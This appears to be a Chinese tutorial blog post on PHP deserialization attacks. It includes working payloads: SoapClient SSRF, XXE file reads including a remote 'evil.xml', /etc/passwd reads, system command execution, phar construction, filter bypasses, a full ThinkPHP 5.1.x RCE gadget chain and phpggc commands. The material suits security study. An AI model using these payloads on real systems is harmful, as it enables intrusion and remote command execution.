---
title: PHP反序列化漏洞
published: 2026-12-20
description: '古人的做法很朴素，肉眼对着那一串括弧冒号引号做分析，然后手动改几个字符，跑几个脚本。挖链子还要小心上下文溢出了'
image: ''
tags: [PHP, 反序列化]
category: 'Web安全'
draft: false 
lang: ''
---

# PHP 反序列化

php的序列化就是把对象转成字符串或phar包来存储，反序列化就是这个的逆过程。如果传入的字符串或phar包能被攻击者修改控制，就会造成安全威胁。

序列化字符串结构：

| 类型             | 结构                                                     | 示例                  | 说明                |
| :--------------- | :------------------------------------------------------- | :-------------------- | :------------------ |
| null             | `N;`                                                     | `N;`                  | null                |
| bool             | `b:0;` / `b:1;`                                          | `b:1;`                | true/false          |
| int              | `i:<整数>;`                                              | `i:123;`              | 可负数              |
| float            | `d:<浮点数>;`                                            | `d:1.5;`              | double              |
| string           | `s:<字节长度>:"<内容>";`                                 | `s:2:"hi";`           | 长度按**字节**算    |
| array            | `a:<元素个数>:{<键><值>...}`                             | 见下                  | 键值都是序列化片段  |
| object           | `O:<类名长度>:"<类名>":<属性个数>:{<属性名><属性值>...}` | 见下                  | 普通对象            |
| 自定义序列化对象 | `C:<类名长度>:"<类名>":<数据长度>:{<原始数据>}`          | `C:1:"A":3:{foo}`     | 实现 `Serializable` |
| 引用             | `R:<编号>;`                                              | `R:2;`                | 变量引用            |
| 对象引用         | `r:<编号>;`                                              | `r:2;`                | 同一对象重复出现    |
| 枚举             | `E:<长度>:"<枚举类>:<case>";`                            | `E:11:"Suit:Hearts";` | PHP 8.1+            |

```php
serialize([1, "a" => 2]);
//a:2:{i:0;i:1;s:1:"a";i:2;}
```

## POP链

POP（Property-Oriented Programming）属性导向编程，即通过控制类属性的方法构造对象，然后将其序列化得到恶意输入。

> 这个比较简单，以后再补充吧

### 魔术方法

如果类中同时定义了 `__unserialize()` 和 `__wakeup()` 两个魔术方法，则只有 `__unserialize()` 方法会生效，`__wakeup()` 方法会被忽略。

```php
__construct() #类的构造函数
__destruct() #类的析构函数,在对象被销毁时执行该函数
__call() #在对象中调用一个不可访问方法时调用
__callStatic() #用静态方式中调用一个不可访问方法时调用
__get() #获得一个类的成员变量时调用
__set() #设置一个类的成员变量时调用
__isset() #当对不可访问属性调用isset()或empty()时调用
__unset() #当对不可访问属性调用unset()时被调用。
__sleep() #执行serialize()时，先会调用这个函数
__wakeup() #执行unserialize()时，先会调用这个函数
__toString() #类被当成字符串时的回应方法
__invoke() #调用函数的方式调用一个对象时的回应方法
__set_state() #调用var_export()导出类时，此静态方法会被调用。
__clone() #当对象复制完成时调用
__autoload() #尝试加载未定义的类
__debugInfo() #打印所需调试信息序列化结构
```

## 原生类反序列化

### 原生类枚举

```php
<?php
 $classes = get_declared_classes();
 foreach ($classes as $class) {
    $methods = get_class_methods($class);
    foreach ($methods as $method) {
        if (in_array($method, array(
	        '__destruct',
            '__toString',
            '__wakeup',
            '__call',
            '__callStatic',
            '__get',
            '__set',
            '__isset',
            '__unset',
            '__invoke',
            '__set_state'))) {
            print $class . '::' . $method . "\n";
        }
    }
 }
```

常用原生类：

- Error
- Exception
- SoapClient
- DirectoryIterator
- FilesystemIterator
- SimpleXMLElement
- SplFileObject

### SoapClient

[SSRF](SSRF)
 SOAP: Simple Object Access Protocol简单对象访问协议
 php-soap拓展实现了6个类，其中的SoapClient类是用来创建soap数据报文，与wsdl接口进行交互的，格式为XML。
 SoapClient可以实现控制请求头、CRLF实现SSRF

调用SoapClient不存在的方法，触发SoapClient的`__call`魔术方法。

```php
<?php
    $post_msg="token=ctfshow";
    $user_agent="Rollinon^^X-Forwarded-For: 127.0.0.1^^Content-Type: application/x-www-form-urlencoded^^Content-Length: ".strlen($post_msg)."^^^^".$post_msg;
    $uri="Rollinon";
    $target="http://127.0.0.1/flag.php";
    $a=new SoapClient(
        null, // 非wsdl模式
        array(
            'user_agent'=>$user_agent,
            'uri'=>$uri,
            'location'=>$target
        )
    );

    $b=serialize($a);
    $b=str_replace("^^","\r\n",$b);
    echo urlencode($b);
	$c=unserialize($b);
	$c->not_exists_function(); //触发__call()
```

### SimpleXMLElement

[XXE](XXE)
 Libxml2.9后默认不允许解析外部实体，可以通过函数参数LIBXML_NOENT开启解析

本地文件读取

```php
<?php
$a='<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE ANY [
	<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=./1.php">
]>
<x>&xxe;</x>';
$a=new SimpleXMLElement($a,2);
echo $a;
?>
```

远程文件读取

```php
<?php
$a='<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE ANY [
	<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=./1.php">
]>
<x>&xxe;</x>';
$a=new SimpleXMLElement('http://xxx/evil.xml',2,true);
echo $a;
?>
```

### Error

```php
<?php
$a = new Error("payload",1);
echo $a;
```

`__toString`时，只保留错误信息，不保留错误代码，可以绕过hash

```php
\$a->$c($d);
```

考虑调用getMessage，参数可以正常执行

### Exception

实现XSS

```php
<?php
$a = new Exception("<script>alert(1)</script>");
```

### SplFileObject

任意文件读取

```php
<?php
$a = new SplFileObject("/etc/passwd");
foreach ($a as $b){
	echo $b;
}
```

### DirectoryIterator

目录列表

```php
<?php
$dir = new DirectoryIterator("./");
foreach ($dir as $f){
	echo($f."\n");
}
```

使用glob表达式

```php
<?php
$dir = new DirectoryIterator("glob://./*");
foreach ($dir as $f){
	echo($f."\n");
}
```

### FilesystemIterator

目录列表

```php
<?php
$dir = new FilesystemIterator("./");
foreach ($dir as $f){
	echo($f."\n");
}
```

### GlobIterator

第二个参数是文件信息类型索引

```php
$newclass = new GlobIterator('./*.php',0);
```

目录列表

```php
<?php
$iterator = new GlobIterator(__DIR__ . './*.php');
while ($iterator->valid()) {
	echo $iterator->current()->getFilename() . '</br>';
	$iterator->next();
}
?>
```

### ReflectionFunction

通过invokeArgs执行命令

```php
<?php
$a=new ReflectionFunction('call_user_func');
$a->invokeArgs(array('system','whoami'));

$a=new ReflectionFunction('system');
$a->invokeArgs(array('whoami'));
?>
```

## Session反序列化

### 参数可控

利用session_start()在通过GET/POST/Cookie提交PHPSESSID时，重用现有会话。PHP内部调用会话管理器的open和read回调函数。通过read回调函数返回现有会话数据时，PHP会自动反序列化数据并填充$_SESSION超级全局变量

键名不影响反序列化，可以直接对值进行修改

```php
ini_set('session.serialize_handler', '处理器');
session_start();
$_SESSION['key'] = $_GET['key'];

session_start(['serialize_handler'=>'php_serialize'])
```

| 处理器名称    | 存储格式                                                     |
| ------------- | ------------------------------------------------------------ |
| php           | 键名 + 竖线 + 经过`serialize()`函数序列化处理的值            |
| php_binary    | 键名的长度对应的 ASCII 字符 + 键名 + 经过`serialize()`函数序列化处理的值 |
| php_serialize | 经过serialize()函数序列化处理的数组(php>=5.5.4)              |

session以文件形式存储于/tmp/sess_PHPSESSID
 Codeigniter框架下，存储于/tmp/ci_sessionPHPSESSID

PHP在反序列化存储的$_SESSION数据时的使用的处理器和序列化时使用的处理器不同，会导致数据无法正确反序列化。php_serialize处理器存储后，注入竖线+反序列化数据，会被php处理将前面解析为键名，从而任意反序列化

### Session上传

[文件包含 > session包含](文件包含#session包含)
 session.upload_progress.enabled为on

```http
POST /index.php HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryMqSj2Tz8AxR9Q8s2
Cookie: PHPSESSID=15143f3af002c491a8d476cf76cdda0a
Connection: close

------WebKitFormBoundaryMqSj2Tz8AxR9Q8s2
Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"

123
------WebKitFormBoundaryMqSj2Tz8AxR9Q8s2
Content-Disposition: form-data; name="file"; filename="|serial"
Content-Type: text/plain

a
------WebKitFormBoundaryMqSj2Tz8AxR9Q8s2--
```

## phar反序列化

```php
<?php 
class test{ 
	public $name='phpinfo();'; 
} 
$phar=new phar('test.phar');//后缀名必须为phar 
$phar->startBuffering(); 
$phar->setStub("<?php __HALT_COMPILER();?>");//设置stub 
$obj=new test(); 
$phar->setMetadata($obj);//自定义的meta-data存入manifest 
$phar->addFromString("flag.txt","flag");//添加要压缩的文件 
//签名自动计算 
$phar->stopBuffering(); 
?>
zlib:phar://
compress.bzip://phar://
compress.bzip2://phar://
compress.zlib://phar://
php://filter/resource=phar://
```

可对phar文件压缩上传，绕过字符串检查

```sh
gzip phar.phar 
tar -cf test.tar .phar/ 
$zip->setArchiveComment(serialize($o)); //zip 注释写序列化字符串
bzip2 phar.phar
```

压缩后访问方法
 `phar://xx.jpg/1.phar`

## 特性

### 数组

如果⼀个数组的第⼀个元素为对象（或者是类名），第⼆个元素为该对象的⽅法名，然后对数组做函数调⽤，那么就会调⽤该对象的该⽅法

```php
<?php
class GetFlag{        
	public function get_flag(){
		echo "我是get_flag()"; 
	}
}
$arr = [new GetFlag, 'get_flag']; // 或者是["GetFlag", 'get_flag']
$arr();
```

### wakeup绕过

cve-2016-7124
 PHP5 < 5.6.25、PHP7 < 7.0.10、php7 以上版本
 序列化对象的属性数大于真实的属性数时，不会触发wakeup

[O绕过](#O绕过)

### 黑名单绕过

把s改为S，那么就可以\00表⽰\0字符（hex绕过） 这种⽅法可以⽤于绕过各种关键字的过滤

```php
<?php
function decorate($top, $niddle, $hexstring) { 
	$arr = explode(':', $top); 
	for ($i = 0; $i < count($arr); $i++) { 
		if (strpos($arr[$i], $niddle) !== false) { 
			$arr[$i - 2] = preg_replace('/s/', 'S', $arr[$i - 2]); 
			$arr[$i] = str_replace($niddle, $hexstring, $arr[$i]); 
		}} 
	return join(':', $arr); 
} 
echo decorate($ser, "flag", '\66\6c\61\67');
```

### 空字节绕过

使用黑名单绕过的方式生成\00

7.1+版本：由于PHP的容错机制，对属性的权限标识符已经不敏感，因此可以本地将属性改成public然后序列化

### 快速析构

删去序列化字符串结尾的`}`

### 指针和引用

如果想让a属性永远等于b属性，可以`$this->a=&$this->b`

### 字符串逃逸

在序列化后反序列化前，字符替换函数使字符串长度发生变化

```php
str_replace('x','yy',$str);
// aaaaa被挤出去，属性被篡改为123456
a:2:{i:0;s:46:"mikasaxxxxxxxxxxxxxxxxxxxx";i:1;s:6:"123456";}";i:1;s:5:"aaaaa";}
a:2:{i:0;s:46:"mikasayyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy";i:1;s:6:"123456";}";i:1;s:5:"aaaaa";}

str_replace("xx","y",$str);
// biubiu被当作前面的字符串，属性被篡改为123456
a:2:{i:0;s:46:"mikasaxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx";i:1;s:5:"biubiu";}";i:1;s:6:"123456";}
a:2:{i:0;s:46:"mikasayyyyyyyyyyyyyyyyyyyy";i:1;s:5:"biubiu";}";i:1;s:6:"123456";}
```

### O绕过

O标识符代表对象类型，而C标识符代表类名类型。如果将O替换为C，则在反序列化时会将其解释为一个新的类名字符串，从而创建一个新的类而不是对象。
 可以绕过wakeup

实现unserialize接口的类

- ArrayObject::unserialize
- ArrayIterator::unserialize
- RecursiveArrayIterator::unserialize
- SplObjectStorage::unserialize

#### ArrayObject

```php
$a = new ArrayObject;
$a -> a = new class();
echo serialize($a);
```

#### SplStack

```php
$a=new SplStack();
$a->push(new evil());
$b=serialize($a);
echo($b);
```

## 框架反序列化链

### ThinkPHP

#### 5.0.23

#### 5.1.x

5.1.3 < tp < 5.1.37
 全局搜索`__destruct`，唯一可用的入口是think\process\pipes的Windows类
 其中

```php
public function __destruct()  
{  
    $this->close();  
    $this->removeFiles();  
}
private function removeFiles()  
{  
    foreach ($this->files as $filename) {  
        if (file_exists($filename)) { 
        //file_exists参数为string类型，能够触发__toString
            @unlink($filename);  
        }  
    }  
    $this->files = [];  
}
```

全局搜索`__toString`，`think\model\concern`的Conversion trait可用，其被Model类使用，而Model是抽象类，全局搜索`extends Model`，其唯一实现类是Pivot，所以使用Pivot创建对象

因此有

```php
namespace think\process\pipes;  
  
use think\model\Pivot;  
class Windows  
{  
    private $files = [];  
  
    public function __construct()  
    {  
        $this->files=[new Pivot()];  
    }  
}  
```

Conversion中

```php
public function __toString()  
{  
    return $this->toJson();  
}
public function toJson($options = JSON_UNESCAPED_UNICODE)  
{  
    return json_encode($this->toArray(), $options);  
}
public function toArray()  
{  
...
    // 追加属性（必须定义获取器）  
    if (!empty($this->append)) {  
        foreach ($this->append as $key => $name) {  
            if (is_array($name)) {  
                // 追加关联对象属性  
                $relation = $this->getRelation($key);  
// 被赋值为null，进入if
                if (!$relation) {  
                    $relation = $this->getAttr($key);  
//赋值为$this->data[$key]
                    $relation->visible($name);  
//如果$this->data[$key]对象不存在visible方法，可以调用__call
                }  
  
                $item[$key] = $relation->append($name)->toArray();  
}
```

其中

```php
public function getRelation($name = null)  
{  
    if (is_null($name)) {  
        return $this->relation;  
    } elseif (array_key_exists($name, $this->relation)) {  
        return $this->relation[$name];  
    }  
    return;  
}
public function getAttr($name, &$item = null)  
{  
    try {  
        $notFound = false;  
        $value    = $this->getData($name);  
    }
    ...
public function getData($name = null)  
{  
    if (is_null($name)) {  
        return $this->data;  
    } elseif (array_key_exists($name, $this->data)) {  
        return $this->data[$name];  
    } elseif (array_key_exists($name, $this->relation)) {  
        return $this->relation[$name];  
    }  
    throw new InvalidArgumentException('property not exists:' . static::class . '->' . $name);  
}
```

全局搜索`__call`，Request的`__call`能够执行命令
 `$this->data[$key]`要求`$append`与`$data`的键相同，于是有

```php
namespace think;  
abstract class Model{  
    protected $append = [];  
    private $data = [];  
    function __construct(){  
        $this->append = ["m3thy1"=>["666"]];  
        $this->data = ["m3thy1"=>new Request()];  
    }  
}  
```

其中Request成员方法isAjax可以控制参数

```php
public function __call($method, $args) 
//__call("visible",["calc.exe","calc"])
{  
    if (array_key_exists($method, $this->hook)) {  
        array_unshift($args, $this);  
//$args=[$this,"calc.exe","calc"]
        return call_user_func_array($this->hook[$method], $args);  
//使$this->hook['visible']为$this->isAjax即[$this,"isAjax"]
    }  
  
    throw new Exception('method not exists:' . static::class . '->' . $method);  
}
public function isAjax($ajax = false)  
{  
    $value  = $this->server('HTTP_X_REQUESTED_WITH');  
    $result = 'xmlhttprequest' == strtolower($value) ? true : false;  
  
    if (true === $ajax) {  
        return $result;  
    }  
  
    $result           = $this->param($this->config['var_ajax']) ? true : $result;  
//控制config['var_ajax']为要请求的参数变量名
    $this->mergeParam = false;  
    return $result;  
}
public function param($name = '', $default = null, $filter = '')  
{  
    if (!$this->mergeParam) {  
        $method = $this->method(true);  
  
        // 自动获取请求变量  
        switch ($method) {  
            case 'POST':  
                $vars = $this->post(false);  
                break;  
	        ...
            default:  
                $vars = [];  
        }  
  
        // 当前请求参数和URL地址中的参数合并  
        $this->param = array_merge($this->param, $this->get(false), $vars, $this->route(false));  
//使$this->param=请求参数键的数组
        $this->mergeParam = true;  
    }  
  
    if (true === $name) {
	... 
    }  
  
    return $this->input($this->param, $name, $default, $filter);  
//不符合if条件
}
public function input($data = [], $name = '', $default = null, $filter = '')  
{  
    if (false === $name) {  
        // 获取原始数据  
        return $data;  
    }  
  
    $name = (string) $name;  
    if ('' != $name) {  
        // 解析name  
        if (strpos($name, '/')) {  
            list($name, $type) = explode('/', $name);  
        }  
  
        $data = $this->getData($data, $name);  
//能够实现$data = $data[$name]
//$data = $this->param[$this->config['var_ajax']]
... 
    // 解析过滤器  
    $filter = $this->getFilter($filter, $default);  
	if (is_array($data)) {  
	    ...
	} else {  
	    $this->filterValue($data, $name, $filter);  
	}
    return $data;  
}
protected function getFilter($filter, $default)  
{  
    if (is_null($filter)) { //相当于$filter===NULL
        $filter = [];  
    } else {  
        $filter = $filter ?: $this->filter;  
//控制$this->filter为数组["func"]
        if (is_string($filter) && false === strpos($filter, '/')) {  
            $filter = explode(',', $filter);  
        } else {  
            $filter = (array) $filter;  //保持不变
        }  
    }  
  
    $filter[] = $default;  
//追加一个空串,["func",""]
    return $filter;  
}
private function filterValue(&$value, $key, $filters)  
{  
    $default = array_pop($filters);  
//把追加的空串弹出,["func"]
    foreach ($filters as $filter) {  
        if (is_callable($filter)) {  
            // 调用函数或者方法过滤  
            $value = call_user_func($filter, $value); 
            //RCE func($data)
//$this->filter($this->param[$this->config['var_ajax']])
        }
        ...
    }  
	...
}
```

于是有

```php
namespace think;
class Request  
{  
    protected $hook;  
    protected $filter;  
    protected $config;  
    function __construct(){  
        $this->filter = "system";
        $this->config = ["var_ajax"=>'cmd'];  
        $this->hook = ["visible"=>[$this,"isAjax"]];  
    }  
}  
```

于是构造链子

```php
<?php  
namespace think;  
abstract class Model{  
    protected $append;  
    private $data;  
    function __construct(){  
        $this->append = ["m3thy1"=>["666"]];  
        $this->data = ["m3thy1"=>new Request()];  
    }  
}  
class Request  
{  
    protected $hook;  
    protected $filter;  
    protected $config;  
    function __construct(){  
        $this->filter = "system";  
        $this->config = ["var_ajax"=>'cmd'];  
        $this->hook = ["visible"=>[$this,"isAjax"]];  
    }  
}  

namespace think\process\pipes;  
use think\model\Pivot;  
class Windows  
{  
    private $files;  
    public function __construct()  
    {  
        $this->files=[new Pivot()];  
    }  
}  

namespace think\model;  
use think\Model;
class Pivot extends Model  
{  
}  
use think\process\pipes\Windows;  
echo base64_encode(serialize(new Windows()));  
?>
```

### phpggc

面向框架的反序列化利用工具

```
phpggc Laravel/RCE9 system 'id'
phpggc Monolog/RCE1 system 'cat /flag' -b   # base64 输出
```

